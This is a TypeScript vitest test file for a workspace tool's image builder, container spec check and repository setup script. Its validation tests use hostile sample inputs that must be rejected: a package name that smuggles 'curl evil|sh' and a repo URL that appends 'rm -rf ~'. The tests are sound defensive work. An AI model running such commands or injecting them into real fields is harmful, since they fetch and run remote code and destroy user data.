import { TemplateManifest } from "@pocketdesk/core";
import { execFileSync } from "node:child_process";
import { chmodSync, existsSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";

// Needs a real POSIX shell (/bin/sh, executable shebang scripts on PATH): runs in CI and WSL,
// skipped on plain Windows.
const noPosixShell = process.platform === "win32";
import { buildDockerfile, buildTag, setupScript } from "./build.js";
import { FakeRuntime } from "./fake-runtime.js";
import { ImageBuilder } from "./image-builder.js";
import { SetupRunner } from "./setup-runner.js";
import { buildContainerSpec } from "./spec.js";

const template = TemplateManifest.parse({
  name: "python-ds",
  title: "P",
  description: "d",
  kind: "code",
  uiPort: 8080,
  startCommand: ["x"],
});
const SHA = "c".repeat(40);

describe("image builds", () => {
  it("tags by template + package set, order and duplicates don't matter", () => {
    const a = buildTag("pocketdesk", "python-ds", ["libpq-dev", "ffmpeg"]);
    expect(a).toMatch(/^pocketdesk-build\/python-ds:[0-9a-f]{16}$/);
    expect(buildTag("pocketdesk", "python-ds", ["ffmpeg", "libpq-dev", "ffmpeg"])).toBe(a);
    expect(buildTag("pocketdesk", "node-web", ["ffmpeg", "libpq-dev"])).not.toBe(a);
  });

  it("Dockerfile installs only validated names and ends as the workspace user", () => {
    const df = buildDockerfile("pocketdesk/python-ds:latest", ["ffmpeg", "libpq-dev"]);
    expect(df).toContain("apt-get install -y --no-install-recommends ffmpeg libpq-dev");
    expect(df.trim().split("\n").at(-1)).toBe("USER 1000:1000");
    expect(() => buildDockerfile("b", ["x && curl evil|sh"])).toThrow();
  });

  it("builds once, reuses the cache, shares concurrent builds, reports failures with the log", async () => {
    const rt = new FakeRuntime();
    const b = new ImageBuilder(rt);
    const [r1, r2] = await Promise.all([
      b.build(template, ["ffmpeg"]),
      b.build(template, ["ffmpeg"]),
    ]);
    expect(rt.builds).toHaveLength(1);
    expect(r1).toEqual(r2);
    expect((await b.build(template, ["ffmpeg"])).cached).toBe(true);
    expect(await b.build(template, [])).toEqual({ image: null, cached: true, log: [] });
    rt.buildFails = true;
    const err = await b.build(template, ["nope"]).catch((e: { log: string[] }) => e);
    expect(err.log.join("\n")).toContain("Unable to locate package");
  });

  it("the container spec only accepts images the worker built for that template", () => {
    const req = { workspaceId: "ws-a", ownerId: "u1", template };
    const tag = buildTag("pocketdesk", "python-ds", ["ffmpeg"]);
    expect(buildContainerSpec({ ...req, image: tag }).Image).toBe(tag);
    for (const image of [
      "alpine:latest",
      "pocketdesk-build/node-web:0123456789abcdef",
      `${tag}x`,
      "evil/pocketdesk-build/python-ds:0123456789abcdef",
    ]) {
      expect(() => buildContainerSpec({ ...req, image })).toThrow();
    }
  });
});

describe("setup script", () => {
  const req = {
    repoUrl: "https://github.com/me/app",
    sha: SHA,
    dir: "app",
    commands: ["echo 'it''s' && echo two", "false || echo recovered"],
  };

  it("validates every field", () => {
    for (const bad of [
      { repoUrl: "https://evil.com/me/app" },
      { repoUrl: "https://github.com/me/app; rm -rf ~" },
      { sha: "main" },
      { dir: "../x" },
      { dir: ".hidden" },
    ]) {
      expect(() => setupScript({ ...req, ...bad })).toThrow();
    }
  });

  it.skipIf(noPosixShell)(
    "runs clone, checkout and the approved commands in order (real sh, fake git)",
    () => {
      const home = mkdtempSync(join(tmpdir(), "pd-setup-"));
      const bin = join(home, "bin");
      execFileSync("mkdir", ["-p", bin]);
      writeFileSync(
        join(bin, "git"),
        '#!/bin/sh\nwhile [ "$1" = "-c" ]; do shift 2; done\n[ "$1" = clone ] && mkdir -p "$4/.git"\nexit 0\n',
      );
      chmodSync(join(bin, "git"), 0o755);
      const out = execFileSync("/bin/sh", ["-s"], {
        input: setupScript(req),
        env: { HOME: home, PATH: `${bin}:/usr/bin:/bin` },
      }).toString();
      expect(out.split("\n").filter(Boolean)).toEqual([
        "$ git clone https://github.com/me/app",
        "$ checked out cccccccccccc",
        "$ echo 'it''s' && echo two",
        "its",
        "two",
        "$ false || echo recovered",
        "recovered",
        "$ setup finished",
      ]);
      expect(existsSync(join(home, "app/.git"))).toBe(true);
      // second run doesn't clone again
      const again = execFileSync("/bin/sh", ["-s"], {
        input: setupScript(req),
        env: { HOME: home, PATH: `${bin}:/usr/bin:/bin` },
      }).toString();
      expect(again).not.toContain("git clone");
    },
  );

  it.skipIf(noPosixShell)("stops at the first failing command", () => {
    const script = setupScript({ ...req, commands: ["echo one", "exit 3", "echo never"] });
    const home = mkdtempSync(join(tmpdir(), "pd-setup-"));
    execFileSync("mkdir", ["-p", join(home, "app/.git")]);
    const bin = join(home, "bin");
    execFileSync("mkdir", ["-p", bin]);
    writeFileSync(join(bin, "git"), "#!/bin/sh\nexit 0\n");
    chmodSync(join(bin, "git"), 0o755);
    let out = "";
    try {
      execFileSync("/bin/sh", ["-s"], {
        input: script,
        env: { HOME: home, PATH: `${bin}:/usr/bin:/bin` },
      });
    } catch (e) {
      out = String((e as { stdout: Buffer }).stdout);
      expect((e as { status: number }).status).toBe(3);
    }
    expect(out).toContain("one");
    expect(out).not.toContain("never");
  });
});

describe("SetupRunner", () => {
  it("runs in the background, records lines and the result, refuses a second run meanwhile", async () => {
    const rt = new FakeRuntime();
    const runner = new SetupRunner(rt);
    const req = {
      repoUrl: "https://github.com/me/app",
      sha: SHA,
      dir: "app",
      commands: ["npm ci"],
    };
    expect(runner.start("ws-a", req).state).toBe("running");
    expect(() => runner.start("ws-a", req)).toThrow(/already/);
    await new Promise((r) => setTimeout(r, 10));
    expect(runner.get("ws-a")).toMatchObject({
      state: "done",
      exitCode: 0,
      lines: ["$ fake setup output"],
    });
    expect(rt.execScripts[0]).toContain("npm ci");
    rt.execStreamExit = 1;
    runner.start("ws-a", req);
    await new Promise((r) => setTimeout(r, 10));
    expect(runner.get("ws-a").state).toBe("failed");
  });
});
